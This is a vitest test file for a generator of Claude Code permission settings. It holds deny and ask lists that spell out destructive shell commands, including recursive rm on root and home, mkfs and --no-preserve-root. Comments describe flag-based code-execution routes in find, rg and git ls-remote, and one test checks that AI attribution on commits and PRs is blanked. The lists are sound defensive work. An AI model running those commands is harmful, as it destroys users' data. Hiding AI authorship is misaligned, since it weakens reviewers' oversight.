import { describe, it, expect } from "vitest";
import { buildClaudeSettings } from "../build-settings.ts";
import type { NavoriConfig } from "../../../lib/config/config.ts";
import { loadPlugin, type LoadedPlugin } from "../../../lib/config/plugins.ts";
import { buildCodexRules } from "../../codex/build-rules.ts";
import { readCliVersion } from "../../../lib/render/bundled-assets.ts";

const MINIMAL_CONFIG = {
  name: "test",
  engines: ["claude"],
  preset: "custom",
  version: "1.0.0",
  language: "es",
  branchBase: "main",
  commits: "conventional-es",
} as unknown as NavoriConfig;

function withQG(): NavoriConfig {
  return {
    ...MINIMAL_CONFIG,
    qualityGate: { fast: "pnpm typecheck", full: "pnpm test" },
  } as NavoriConfig;
}

function makePlugin(overrides: Partial<LoadedPlugin["manifest"]>): LoadedPlugin {
  return {
    manifest: {
      id: overrides.id ?? "p",
      name: overrides.name ?? "P",
      description: "...",
      version: "0.0.1",
      managed: [],
      ...overrides,
    } as LoadedPlugin["manifest"],
    packageRoot: "/tmp/fake",
    managedAssets: [],
    scriptAssets: [],
    skillAssets: [],
  };
}

describe("buildClaudeSettings — base shape", () => {
  it("includes the $navori ownership marker stamped with the CLI version", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const navori = s.$navori as { managed: boolean; version: string };
    expect(navori.managed).toBe(true);
    // The CLI's release version, not @navori/core's frozen 0.0.1: this stamp is
    // the anti-rollback signal `lib/removable.ts` reads before deleting the file
    // (#538), so it has to move on the same scale as a managed block's
    // `version=`.
    expect(navori.version).toBe(readCliVersion());
  });

  it("ships base permissions.allow entries (read-only git checks)", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const allow = (s.permissions as { allow: string[] }).allow;
    expect(allow).toContain("Bash(git status*)");
    expect(allow).toContain("Bash(git diff*)");
  });

  // Covers: R48
  it("allow incluye navori plan render y plan update y Codex no traduce allow", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const perms = s.permissions as { allow: string[]; ask: string[]; deny: string[] };
    expect(perms.allow).toContain("Bash(navori plan render:*)");
    expect(perms.allow).toContain("Bash(navori plan update:*)");
    const { body } = buildCodexRules({ allow: perms.allow, ask: [], deny: [] });
    expect(body).not.toContain("render");
    expect(body).not.toContain("update");
  });

  it("ships read-only allow entries so trivial reads don't prompt (native tools + file inspection)", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const allow = (s.permissions as { allow: string[] }).allow;
    // Native read-only tools — cannot write or execute.
    expect(allow).toContain("Read");
    expect(allow).toContain("Glob");
    expect(allow).toContain("Grep");
    // File inspection without any destructive flag.
    expect(allow).toContain("Bash(cat:*)");
    expect(allow).toContain("Bash(ls:*)");
    // Search / text inspection — read-only, no in-place write mode.
    expect(allow).toContain("Bash(grep:*)");
    expect(allow).toContain("Bash(ast-grep:*)");
    expect(allow).toContain("Bash(jq:*)");
    expect(allow).toContain("Bash(diff:*)");
    // Read-only git introspection.
    expect(allow).toContain("Bash(git blame*)");
    expect(allow).toContain("Bash(git config --get*)");
    expect(allow).toContain("Bash(git remote -v*)");
    // Destructive ops stay OUT of allow (they live in ask/deny).
    expect(allow).not.toContain("Bash(rm:*)");
    // Commands that LOOK read-only but can EXECUTE arbitrary code via a
    // smuggled flag stay out — permission patterns match by prefix and can't
    // exclude an inner flag:
    //   find (-delete/-exec), env/xargs (command runners), sed (-i),
    //   awk (system()/print > file), rg (--pre/--pre-glob run a command).
    for (const danger of ["find", "env", "xargs", "sed", "awk", "rg"]) {
      expect(allow.some((r) => r.startsWith(`Bash(${danger}`))).toBe(false);
    }
    // Tools that can WRITE an arbitrary file via argv stay out:
    //   sort -o <file>, uniq <in> <out>.
    expect(allow.some((r) => r.startsWith("Bash(sort"))).toBe(false);
    expect(allow.some((r) => r.startsWith("Bash(uniq"))).toBe(false);
    // git subcommands that reach the network (SSRF) or run a remote helper
    // stay out: ls-remote (--upload-pack RCE + arbitrary URL), remote show.
    expect(allow).not.toContain("Bash(git ls-remote*)");
    expect(allow).not.toContain("Bash(git remote show*)");
    // git subcommands that mutate refs/config must not slip in via a bare prefix.
    expect(allow).not.toContain("Bash(git tag*)");
    expect(allow).not.toContain("Bash(git config*)");
    expect(allow).not.toContain("Bash(git remote*)");
  });

  // Smoke check only — three entries sampled by hand. The rm family's real
  // coverage is the DERIVED matrix below ("recursive-rm permissions"); sampling
  // a list you wrote yourself is what let it stay asymmetric for months.
  it("ships permissions.deny for catastrophic, no-legit-use commands (hard block)", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const deny = (s.permissions as { deny: string[] }).deny;
    expect(deny).toContain("Bash(rm -rf /*)");
    expect(deny).toContain("Bash(sudo rm *)");
    expect(deny).toContain("Bash(mkfs*)");
  });

  it("hides every AI attribution Claude Code would add to commits and PRs", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    expect(s.attribution).toEqual({ commit: "", pr: "", sessionUrl: false });
    // The deprecated key would be ignored once `attribution` is set; shipping it
    // too would only be noise.
    expect(s).not.toHaveProperty("includeCoAuthoredBy");
  });

  it("ships permissions.ask for destructive-but-sometimes-legit commands (human confirm)", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const ask = (s.permissions as { ask: string[] }).ask;
    expect(ask).toContain("Bash(rm -rf *)");
    expect(ask).toContain("Bash(git push --force*)");
    expect(ask).toContain("Bash(git reset --hard*)");
  });

  it("always injects the defensive guard PreToolUse(Bash) hook, regardless of config", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const pre = (
      s.hooks as { PreToolUse: Array<{ matcher?: string; hooks: Array<{ command: string }> }> }
    ).PreToolUse;
    const guard = pre.find((b) => b.hooks.some((h) => h.command.includes("guard-destructive.sh")));
    expect(guard).toBeDefined();
    expect(guard?.matcher).toBe("Bash");
  });

  it("always injects the managed-drift PostToolUse watcher, on every write tool (#530, #775)", () => {
    // Unconditional on purpose. The freeze it detects is silent, so a watcher
    // that ships off by default would protect only the repos that already knew
    // to ask for it — the same reason the guard above has no config switch.
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const post = (
      s.hooks as { PostToolUse?: Array<{ matcher?: string; hooks: Array<{ command: string }> }> }
    ).PostToolUse;
    const watcher = post?.find((b) =>
      b.hooks.some((h) => h.command.includes("managed-drift-watch.sh")),
    );
    expect(watcher).toBeDefined();
    // Every tool that can WRITE a file, and nothing else: a managed file cannot
    // be rewritten by a Read or a Glob, so firing on those would multiply the
    // cost for nothing. `Bash` alone was the #775 hole — this script never
    // reads `tool_name`, so the matcher is the only statement about when it
    // runs, and a native `Edit` over CLAUDE.md left it silent.
    expect(watcher?.matcher).toBe("Bash|Edit|Write|NotebookEdit");
    for (const write of ["Bash", "Edit", "Write", "NotebookEdit"]) {
      expect(watcher?.matcher?.split("|")).toContain(write);
    }
    expect(watcher?.matcher).not.toContain("Read");
  });

  it("always injects the worktree-reclaim SessionEnd hook (#527)", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const end = (
      s.hooks as { SessionEnd?: Array<{ hooks: Array<{ command: string; timeout?: number }> }> }
    ).SessionEnd;
    const reclaim = end
      ?.flatMap((b) => b.hooks)
      .find((h) => h.command.includes("worktree-reclaim.sh"));
    expect(reclaim).toBeDefined();
    // Wider than its neighbours on purpose: it shells out to `gh` once per
    // candidate worktree, and a timeout kill would leave the sweep half done.
    expect(reclaim?.timeout).toBe(30);
  });

  it("does NOT inject quality-gate hook when config.qualityGate.fast is unset", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const pre =
      (s.hooks as { PreToolUse?: Array<{ hooks: Array<{ command: string }> }> }).PreToolUse ?? [];
    const qg = pre.find((b) =>
      b.hooks.some((h) => h.command.includes("quality-gate-pre-commit.sh")),
    );
    expect(qg).toBeUndefined();
  });

  it("always registers the SessionStart context hook on all five sources", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const ss = (
      s.hooks as {
        SessionStart?: Array<{ matcher?: string; hooks: Array<{ command: string }> }>;
      }
    ).SessionStart;
    const bucket = ss?.find((b) =>
      b.hooks.some((h) => h.command.includes("session-start-context.sh")),
    );
    expect(bucket).toBeDefined();
    // The FIVE documented sources, `clear` and `fork` included (#774): those two
    // are the sessions with the least context, so a matcher that skipped them
    // skipped the case the hook exists for.
    expect(bucket?.matcher?.split("|").sort()).toEqual([
      "clear",
      "compact",
      "fork",
      "resume",
      "startup",
    ]);
    expect(bucket?.hooks[0]?.command).toContain("$CLAUDE_PROJECT_DIR");
  });

  it("registers the handoff validator on PostToolUse(Agent|Task), not SubagentStop", () => {
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    const hooks = s.hooks as {
      PostToolUse?: Array<{ matcher?: string; hooks: Array<{ command: string }> }>;
      SubagentStop?: unknown;
    };
    const bucket = hooks.PostToolUse?.find((b) =>
      b.hooks.some((h) => h.command.includes("subagent-stop-handoff.sh")),
    );
    expect(bucket).toBeDefined();
    // `Agent|Task`: on SubagentStop the additionalContext goes to the SUBAGENT,
    // and the reader of this note is the leader (#774).
    expect(bucket?.matcher).toBe("Agent|Task");
    expect(bucket?.hooks[0]?.command).toContain("$CLAUDE_PROJECT_DIR");
    // …and the old registration is gone, not merely shadowed by the new one.
    expect(hooks.SubagentStop).toBeUndefined();
  });

  it("no longer registers anything on PreCompact (#774)", () => {
    // PreCompact has no documented channel to the model: the host discards that
    // hook's `systemMessage`/`continue`, and the "where the reminder appears"
    // list omits the event. The reminder moved to SessionStart(compact).
    const s = buildClaudeSettings(MINIMAL_CONFIG, []);
    expect((s.hooks as { PreCompact?: unknown }).PreCompact).toBeUndefined();
    expect(JSON.stringify(s)).not.toContain("precompact-session-summary");
  });

  // Covers: R27
  it("does NOT register the Stop verify hook unless config.hooks.verifyOnStop is set", () => {
    const cfg = { ...MINIMAL_CONFIG, hooks: { modelAdvisor: true } } as unknown as NavoriConfig;
    const s = buildClaudeSettings(cfg, []);
    const stop = (s.hooks as { Stop?: Array<{ hooks: Array<{ command: string }> }> }).Stop ?? [];
    const commands = stop.flatMap((b) => b.hooks.map((h) => h.command));
    expect(commands.some((c) => c.includes("stop-verify-reminder.sh"))).toBe(false);
    // model-advisor rides Stop regardless of verifyOnStop (spec 0039 R27), once hooks.modelAdvisor opts in (#1484).
    expect(commands.some((c) => c.includes("model-advisor.sh"))).toBe(true);
  });

  it("registers the Stop verify-before-done hook when config.hooks.verifyOnStop is true", () => {
    const cfg = { ...MINIMAL_CONFIG, hooks: { verifyOnStop: true } } as unknown as NavoriConfig;
    const stop = (
      buildClaudeSettings(cfg, []).hooks as {
        Stop?: Array<{ matcher?: string; hooks: Array<{ command: string }> }>;
      }
    ).Stop;
    const bucket = stop?.find((b) =>
      b.hooks.some((h) => h.command.includes("stop-verify-reminder.sh")),
    );
    expect(bucket).toBeDefined();
    expect(bucket?.hooks[0]?.command).toContain("$CLAUDE_PROJECT_DIR");
  });
});

describe("buildClaudeSettings — dependent PR routing (#769)", () => {
  // Covers: R27
  it("does not register pr-publisher-confirm when publisher is disabled", () => {
    const settings = buildClaudeSettings(
      { ...MINIMAL_CONFIG, harness: { publisher: false } } as NavoriConfig,
      [],
    );
    const hooks = settings.hooks as {
      PreToolUse?: Array<{ hooks: Array<{ command: string }> }>;
    };
    const commands = hooks.PreToolUse?.flatMap((bucket) =>
      bucket.hooks.map((hook) => hook.command),
    );

    expect(commands).not.toContain(
      'bash "$CLAUDE_PROJECT_DIR/.claude/hooks/pr-publisher-confirm.sh"',
    );
  });
});

/**
 * Claude Code matches a Bash pattern by prefix, with a trailing `*` extending
 * it to whatever follows. This models the WIDEST plausible reading (`*` as
 * "any run of characters, including none") on purpose: a negative control has
 * to fail if a new entry could swallow everyday work — or a force push — under
 * any reading, not just the strictest one.
 *
 * The model is spelled out — split on `*`, then walk the literals with
 * `indexOf` — rather than translated into a `new RegExp(...)`. Two reasons,
 * and the second is the one that matters: a derived regex hides the matching
 * rule behind an escape table (miss one metacharacter and `$HOME` silently
 * becomes an anchor), and it is exactly the pattern
 * `detect-non-literal-regexp` flags, so building it here would make this
 * repo's own semgrep gate block every commit of this file. The executable
 * spec of the model is the `MATCHING_SEMANTICS` table below.
 *
 * Module scope, not block scope: #509's rm matrix and #499's `git push` control
 * both need it, and a second copy is a second semantics.
 */
function permissionMatches(pattern: string, command: string): boolean {
  const body = pattern.startsWith("Bash(") ? pattern.slice(5, -1) : pattern;
  if (body.endsWith(":*")) {
    const base = body.slice(0, -2);
    return command === base || command.startsWith(`${base} `);
  }
  const literals = body.split("*");
  const head = literals.shift() ?? "";
  // No `*` at all: the entry is an exact literal and nothing extends it.
  if (literals.length === 0) return command === head;
  const tail = literals.pop() ?? "";
  if (!command.startsWith(head) || !command.endsWith(tail)) return false;

  // Anchors consumed. Every remaining literal must appear in order inside
  // what is left, and taking the EARLIEST occurrence of each is enough — a
  // later occurrence can only ever leave less room for the ones after it.
  let cursor = head.length;
  const end = command.length - tail.length;
  if (cursor > end) return false; // head and tail would overlap
  for (const literal of literals) {
    const at = command.indexOf(literal, cursor);
    if (at < 0 || at + literal.length > end) return false;
    cursor = at + literal.length;
  }
  return true;
}

/**
 * #509, point 3 — `permissions.deny` / `.ask` shared the guard's blind spot.
 *
 * The guard described the danger by the TEXT it usually wears (`-rf`, lowercase)
 * instead of by what `rm` MEANS, and so did these lists: `rm -Rf ~`,
 * `rm --recursive --force /` and `rm -rf --no-preserve-root /` — the one command
 * that actually erases the system root — appeared in NEITHER `deny` nor `ask`.
 * The lists were also asymmetric with themselves: `-rf` carried all six targets,
 * `-fr` only two. Nobody noticed because nothing checked the list's SHAPE.
 *
 * Claude Code permission patterns are PREFIX matches, not regexes: "any order of
 * flags" cannot be expressed in one entry, so covering the axis means
 * ENUMERATING it. The enumeration is therefore a cross product —
 * {recursive-flag spellings} × {sensitive targets} — and this block DERIVES the
 * expected product instead of restating the file. A hand-written list checked
 * against itself is precisely the test that let the asymmetry ship.
 *
 * These rules are DEFENSE IN DEPTH, never the authority. `guard-destructive.sh`
 * exits 2 and PreToolUse hooks are evaluated BEFORE permission rules, so the
 * guard is what stops the compound forms (`cd /tmp && rm -rf ~/`) that no prefix
 * rule can see. The deny list is what remains when the guard is not installed.
 */
describe("buildClaudeSettings — recursive-rm permissions are a derived cross product (#509)", () => {
  const RECURSIVE_FLAGS = ["-r", "-R", "--recursive"];
  const FORCE_FLAGS = ["-f", "--force"];
  /** Short flags fused into one token — both letters, both orders. */
  const FUSED_FLAGS = ["-rf", "-fr", "-Rf", "-fR"];

  /** Every way of writing "recursive rm". Derived once, never typed twice. */
  const RM_SPELLINGS = [
    ...FUSED_FLAGS,
    ...RECURSIVE_FLAGS,
    ...RECURSIVE_FLAGS.flatMap((r) => FORCE_FLAGS.map((f) => `${r} ${f}`)),
    ...FORCE_FLAGS.flatMap((f) => RECURSIVE_FLAGS.map((r) => `${f} ${r}`)),
  ];

  /** The targets a recursive rm must never reach, whatever the spelling. */
  const RM_TARGETS = ["/", "/*", "~", "~/*", "$HOME", "$HOME/*"];

  const permissions = () =>
    buildClaudeSettings(MINIMAL_CONFIG, []).permissions as {
      allow: string[];
      ask: string[];
      deny: string[];
    };

  /**
   * The matching model, written down as a table instead of left implicit inside
   * the matcher. Four shapes exhaust what an entry can look like (exact,
   * trailing `*`, trailing `:*`, inner `*`), and the last rows are the ones a regex
   * translation gets wrong when an escape is missed or when the head and tail
   * anchors are allowed to overlap.
   */
  const MATCHING_SEMANTICS: ReadonlyArray<{
    shape: string;
    pattern: string;
    command: string;
    matches: boolean;
  }> = [
    // EXACT — no `*`, so nothing extends it and no character is a wildcard.
    { shape: "exact", pattern: "Bash(rm -rf /)", command: "rm -rf /", matches: true },
    { shape: "exact", pattern: "Bash(rm -rf /)", command: "rm -rf /tmp", matches: false },
    {
      shape: "exact",
      pattern: "Bash(git checkout .)",
      command: "git checkout . -- x",
      matches: false,
    },
    // …and `.` is plain text, not "any character".
    { shape: "exact", pattern: "Bash(git checkout .)", command: "git checkout x", matches: false },
    // TRAILING `*` — a RAW prefix: it implies no separator and also stands for
    // nothing at all.
    { shape: "trailing *", pattern: "Bash(rm -rf /*)", command: "rm -rf /tmp/x", matches: true },
    { shape: "trailing *", pattern: "Bash(rm -rf /*)", command: "rm -rf /", matches: true },
    { shape: "trailing *", pattern: "Bash(rm -rf /*)", command: "rm -rf ~", matches: false },
    {
      shape: "trailing *",
      pattern: "Bash(rm -rf *)",
      command: "rm -rf node_modules",
      matches: true,
    },
    // Because the prefix is literal, a flag fused into the token escapes it.
    // That is a declared frontier of these lists (`rm -rfv ~` matches nothing),
    // not an accident — the guard hook is what covers it.
    {
      shape: "trailing *",
      pattern: "Bash(rm -rf *)",
      command: "rm -rfv node_modules",
      matches: false,
    },
    // TRAILING `:*` matches a command boundary, not a longer command name.
    {
      shape: "trailing :*",
      pattern: "Bash(navori master init:*)",
      command: "navori master init",
      matches: true,
    },
    {
      shape: "trailing :*",
      pattern: "Bash(navori master init:*)",
      command: "navori master init demo",
      matches: true,
    },
    {
      shape: "trailing :*",
      pattern: "Bash(navori master init:*)",
      command: "navori master initx",
      matches: false,
    },
    // INNER `*` — no entry uses this shape today; pinned so the model stays
    // defined the day one does.
    { shape: "inner *", pattern: "Bash(rm -r * /etc)", command: "rm -r -f /etc", matches: true },
    { shape: "inner *", pattern: "Bash(rm -r * /etc)", command: "rm -r -f /etc/x", matches: false },
    // The head and the tail may not overlap: `rm -r /etc` is too short to carry
    // both `rm -r ` and ` /etc`.
    { shape: "inner *", pattern: "Bash(rm -r * /etc)", command: "rm -r /etc", matches: false },
    // Regex metacharacters are ordinary text: `$HOME` is a literal target of the
    // deny list, never an end-of-string anchor.
    { shape: "literal $", pattern: "Bash(rm -rf $HOME)", command: "rm -rf $HOME", matches: true },
    {
      shape: "literal $",
      pattern: "Bash(rm -rf $HOME/*)",
      command: "rm -rf $HOME/projects",
      matches: true,
    },
  ];

  it("matches by the documented model — literal text, `*` = any run of characters", () => {
    const observed = MATCHING_SEMANTICS.map((row) => ({
      ...row,
      matches: permissionMatches(row.pattern, row.command),
    }));
    expect(observed).toEqual([...MATCHING_SEMANTICS]);
  });

  // Keep the `:*` model bounded to the eight intentionally prompted commands.
  it("recognizes only the intended `:*` ask entries, never a deny entry", () => {
    const { ask, deny } = permissions();
    expect(ask.filter((entry) => entry.includes(":"))).toEqual([
      "Bash(gh issue create:*)",
      "Bash(navori master init:*)",
      "Bash(navori master mode:*)",
      "Bash(navori master ux:*)",
      "Bash(navori master advance:*)",
      "Bash(navori master part:*)",
      "Bash(navori master close:*)",
      "Bash(navori master delivery-baseline:*)",
      "Bash(navori master delivery-queue:*)",
      "Bash(navori master delivery-criterion:*)",
      "Bash(navori master delivery-review:*)",
      "Bash(navori master delivery-decision:*)",
      "Bash(navori master delivery-publication:*)",
      "Bash(navori master delivery-revoke:*)",
      "Bash(navori plan escalation-reset:*)",
      "Bash(navori workspace link:*)",
      "Bash(navori codex trust:*)",
      "Bash(navori workspace add-repo:*)",
      "Bash(navori workspace init:*)",
    ]);
    expect(deny.filter((entry) => entry.includes(":"))).toEqual([]);
  });

  it("denies the FULL product of {flag spelling} × {sensitive target}", () => {
    const { deny } = permissions();
    const expected = RM_SPELLINGS.flatMap((spelling) =>
      RM_TARGETS.map((target) => `Bash(rm ${spelling} ${target})`),
    );
    expect(expected.filter((entry) => !deny.includes(entry))).toEqual([]);
  });

  // The historical defect itself: not a missing family, a RAGGED one. Grouping
  // the shipped entries by spelling and demanding the same target set for each
  // is what `toContain("Bash(rm -rf /*)")` could never catch.
  it("keeps the product SYMMETRIC — every spelling carries every target", () => {
    const { deny } = permissions();
    const bySpelling = new Map<string, Set<string>>();
    for (const entry of deny) {
      const parsed = /^Bash\(rm (.+) (\S+)\)$/.exec(entry);
      if (!parsed) continue;
      const [, spelling, target] = parsed as unknown as [string, string, string];
      if (target.startsWith("--no-preserve-root")) continue;
      const targets = bySpelling.get(spelling) ?? new Set<string>();
      targets.add(target);
      bySpelling.set(spelling, targets);
    }
    expect([...bySpelling.keys()].sort()).toEqual([...RM_SPELLINGS].sort());
    for (const [spelling, targets] of bySpelling) {
      expect({ spelling, targets: [...targets].sort() }).toEqual({
        spelling,
        targets: [...RM_TARGETS].sort(),
      });
    }
  });

  // `--no-preserve-root` disarms the last safety net `rm` itself has and no
  // legitimate use of it exists inside an agent, so it denies on its own — but
  // a prefix rule still has to name the position it sits in, hence one entry
  // per spelling PLUS the flag-first form.
  it("denies `--no-preserve-root` on its own, whatever the target", () => {
    const { deny } = permissions();
    expect(deny).toContain("Bash(rm --no-preserve-root*)");
    const expected = RM_SPELLINGS.map((s) => `Bash(rm ${s} --no-preserve-root*)`);
    expect(expected.filter((entry) => !deny.includes(entry))).toEqual([]);
  });

  it("asks on EVERY spelling of a recursive rm, not only the three it used to know", () => {
    const { ask } = permissions();
    const expected = RM_SPELLINGS.map((s) => `Bash(rm ${s} *)`);
    expect(expected.filter((entry) => !ask.includes(entry))).toEqual([]);
    // Everyday cleanup is legitimate work, so it lands in `ask` (a human
    // confirms) — the point of the widened axis is that `-R` and the long
    // forms now reach that prompt too, instead of running unannounced.
    for (const cmd of ["rm -rf node_modules", "rm -R node_modules", "rm --recursive dist"]) {
      expect(ask.some((pattern) => permissionMatches(pattern, cmd))).toBe(true);
    }
  });

  // NEGATIVE CONTROL: the new entries widen the FLAG axis, never the target
  // axis. Without this, "cover more spellings" could be satisfied by a rule
  // like `Bash(rm -R*)` that hard-blocks `rm -rf node_modules` — daily work,
  // and the fastest way to teach an operator to route around the harness.
  it("never DENIES everyday cleanup, nor anything the allow list pre-approves", () => {
    const { allow, deny } = permissions();
    // RELATIVE targets only, deliberately: the absolute ones carry the OPPOSITE
    // verdict and are pinned in the test right below. Mixing them here would let
    // the widening over absolute paths hide inside a list named "everyday".
    const EVERYDAY = [
      "rm -rf node_modules",
      "rm -R node_modules",
      "rm --recursive --force node_modules",
      "rm -rf ./dist",
      "rm -rf build coverage",
      "rm -Rf .cache",
    ];
    for (const cmd of EVERYDAY) {
      expect({ cmd, denied: deny.filter((p) => permissionMatches(p, cmd)) }).toEqual({
        cmd,
        denied: [],
      });
    }
    // …and no deny entry swallows a command the allow list pre-approves.
    const allowedLiterals = allow
      .filter((rule) => rule.startsWith("Bash("))
      .map((rule) =>
        rule
          .slice(5, -1)
          .replace(/[:*].*$/, "")
          .trim(),
      )
      .filter((literal) => literal.length > 0);
    for (const literal of allowedLiterals) {
      expect({ literal, denied: deny.filter((p) => permissionMatches(p, literal)) }).toEqual({
        literal,
        denied: [],
      });
    }
  });

  // THE OTHER HALF OF THE TRADE-OFF, stated instead of implied. Widening the
  // product does broaden the hard block over ABSOLUTE paths: `rm -r /tmp/x` and
  // `rm -R /Users/me/dev/app/node_modules` now land in `deny`, no prompt, no
  // override. That is chosen, not incidental — `Bash(rm -rf /*)` already imposed
  // it on `main` for one spelling, and the alternative (dropping the `/*` target
  // so the other 18 spellings stay narrower) is precisely the asymmetry #509
  // reported. The cost is named so nobody rediscovers it as a surprise: a
  // recursive rm on an absolute path is no longer available to the agent at all,
  // and legitimate cases (a build dir outside the repo) have to be run by a human
  // outside the harness. Relative cleanup — the everyday case above — is
  // untouched.
  it("DOES deny a recursive rm on an ABSOLUTE path — the accepted cost of the `/*` target", () => {
    const { deny } = permissions();
    const ABSOLUTE: ReadonlyArray<{ cmd: string; by: string }> = [
      { cmd: "rm -r /tmp/x", by: "Bash(rm -r /*)" },
      { cmd: "rm -R /Users/me/dev/app/node_modules", by: "Bash(rm -R /*)" },
      { cmd: "rm --recursive --force /var/tmp/build", by: "Bash(rm --recursive --force /*)" },
    ];
    for (const { cmd, by } of ABSOLUTE) {
      // Asserted as the EXACT set, not `length > 0`: which entry does the
      // blocking is the part that says the widening is the target axis of the
      // product and nothing else.
      expect({ cmd, denied: deny.filter((p) => permissionMatches(p, cmd)) }).toEqual({
        cmd,
        denied: [by],
      });
    }
  });

  // ANTI-FALSE-GREEN on the derivation itself: if the generator lost the
  // uppercase or long-form axis, every assertion above would still be green
  // while the exact blind spot #509 reported came back.
  it("derives a matrix that actually spans the axes it claims", () => {
    expect(RM_SPELLINGS.some((s) => /R/.test(s))).toBe(true);
    expect(RM_SPELLINGS.some((s) => s.includes("--recursive"))).toBe(true);
    expect(RM_SPELLINGS.some((s) => s.includes("--force"))).toBe(true);
    expect(RM_SPELLINGS.some((s) => s.includes(" "))).toBe(true);
    expect(new Set(RM_SPELLINGS).size).toBe(RM_SPELLINGS.length);
    expect(RM_TARGETS).toEqual(expect.arrayContaining(["/", "~", "$HOME"]));
  });
});

describe("buildClaudeSettings — quality-gate hook", () => {
  it("injects PreToolUse Bash hook referencing the QG script when qualityGate.fast set", () => {
    const s = buildClaudeSettings(withQG(), []);
    const pre = (
      s.hooks as {
        PreToolUse: Array<{ matcher: string; hooks: Array<{ command: string; timeout?: number }> }>;
      }
    ).PreToolUse;
    const qg = pre.find((b) =>
      b.hooks.some((h) => h.command.includes("quality-gate-pre-commit.sh")),
    );
    expect(qg).toBeDefined();
    expect(qg?.matcher).toBe("Bash");
    const qgHook = qg?.hooks.find((h) => h.command.includes("quality-gate-pre-commit.sh"));
    expect(qgHook?.timeout).toBe(600);
  });
});

describe("buildClaudeSettings — hook matcher coalescing (no double PreToolUse[Bash])", () => {
  type Bucket = { matcher?: string; hooks: Array<{ command: string }> };
  const preOf = (s: Record<string, unknown>) => (s.hooks as { PreToolUse: Bucket[] }).PreToolUse;

  it("collapses guard + quality-gate into a single Bash matcher bucket", () => {
    const pre = preOf(buildClaudeSettings(withQG(), []));
    const bashBuckets = pre.filter((b) => b.matcher === "Bash");
    expect(bashBuckets).toHaveLength(1);
    // Flattened over the (asserted single) bucket: no index, same commands.
    const cmds = bashBuckets.flatMap((b) => b.hooks.map((h) => h.command));
    expect(cmds.some((c) => c.includes("guard-destructive.sh"))).toBe(true);
    expect(cmds.some((c) => c.includes("quality-gate-pre-commit.sh"))).toBe(true);
  });

  it("folds a plugin's PreToolUse[Bash] hook into the same bucket", () => {
    const plugin = makePlugin({
      id: "gate",
      hooks: [{ event: "PreToolUse", matcher: "Bash", command: "bash .claude/scripts/check.sh" }],
    });
    const pre = preOf(buildClaudeSettings(withQG(), [plugin]));
    const bashBuckets = pre.filter((b) => b.matcher === "Bash");
    expect(bashBuckets).toHaveLength(1);
    // guard + comment-draft-confirm + pr-publisher-confirm + qg + plugin. Lo que
    // este test sostiene es el COALESCING —un solo bucket `Bash`, arriba—, no
    // el número: cada hook PreToolUse(Bash) que el core agregue suma aquí.
    expect(bashBuckets.flatMap((b) => b.hooks)).toHaveLength(5);
  });

  it("keeps distinct matchers in separate buckets", () => {
    const plugin = makePlugin({
      id: "post",
      hooks: [{ event: "PreToolUse", matcher: "Write", command: "bash .claude/scripts/w.sh" }],
    });
    const pre = preOf(buildClaudeSettings(withQG(), [plugin]));
    expect(pre.filter((b) => b.matcher === "Bash")).toHaveLength(1);
    expect(pre.filter((b) => b.matcher === "Write")).toHaveLength(1);
  });
});

describe("buildClaudeSettings — plugin merging", () => {
  it("merges plugin.settingsFragment with permissions concatenation + dedupe", () => {
    const plugin = makePlugin({
      id: "extra",
      settingsFragment: {
        permissions: { allow: ["Bash(pnpm test)", "Bash(git status*)"] },
      },
    });
    const s = buildClaudeSettings(MINIMAL_CONFIG, [plugin]);
    const allow = (s.permissions as { allow: string[] }).allow;
    expect(allow).toContain("Bash(pnpm test)");
    // dedupe: existing `Bash(git status*)` must not be duplicated
    expect(allow.filter((v) => v === "Bash(git status*)").length).toBe(1);
  });

  it("translates plugin.hooks[] from flat shape to Claude Code nested shape", () => {
    const plugin = makePlugin({
      id: "h",
      hooks: [
        { event: "PreToolUse", matcher: "Bash", command: "bash check.sh", timeout: 60 },
        { event: "PostToolUse", command: "echo done" },
      ],
    });
    const s = buildClaudeSettings(MINIMAL_CONFIG, [plugin]);
    const hooks = s.hooks as {
      PreToolUse?: Array<{ matcher?: string; hooks: Array<{ command: string }> }>;
      PostToolUse?: Array<{ matcher?: string; hooks: Array<{ command: string }> }>;
    };
    // The always-on guard and the plugin's Bash hook now share a single
    // Bash bucket (coalesced), so assert on membership, not position.
    const bashBucket = hooks.PreToolUse?.find((b) => b.matcher === "Bash");
    expect(bashBucket?.hooks.some((h) => h.command === "bash check.sh")).toBe(true);
    // Found by CONTENT, not by index: the core's own PostToolUse hook (the
    // #530 drift watcher, matcher "Bash") also lives in this list now, and
    // position said nothing about the translation being tested. Asserting the
    // bucket EXISTS still comes first — `postBucket?.matcher` is `undefined`
    // when the bucket is missing too, so a translation that emitted nothing
    // would otherwise pass.
    const postBucket = hooks.PostToolUse?.find((b) =>
      b.hooks.some((h) => h.command === "echo done"),
    );
    expect(postBucket).toBeDefined();
    expect(postBucket?.matcher).toBeUndefined();
  });

  it("groups multiple plugin hooks on the same event+matcher under one bucket", () => {
    const plugin = makePlugin({
      id: "m",
      hooks: [
        { event: "PreToolUse", matcher: "Bash", command: "a" },
        { event: "PreToolUse", matcher: "Bash", command: "b" },
      ],
    });
    const s = buildClaudeSettings(MINIMAL_CONFIG, [plugin]);
    const pre = (
      s.hooks as { PreToolUse: Array<{ matcher: string; hooks: Array<{ command: string }> }> }
    ).PreToolUse;
    // Both same-event+matcher hooks land in the single Bash bucket (now shared
    // with the always-on guard via coalescing) — one bucket, both commands.
    const bashBuckets = pre.filter((b) => b.matcher === "Bash");
    expect(bashBuckets).toHaveLength(1);
    const cmds = bashBuckets.flatMap((b) => b.hooks.map((h) => h.command));
    expect(cmds).toContain("a");
    expect(cmds).toContain("b");
  });
});

describe("buildClaudeSettings — effortLevel from orchestrator tier", () => {
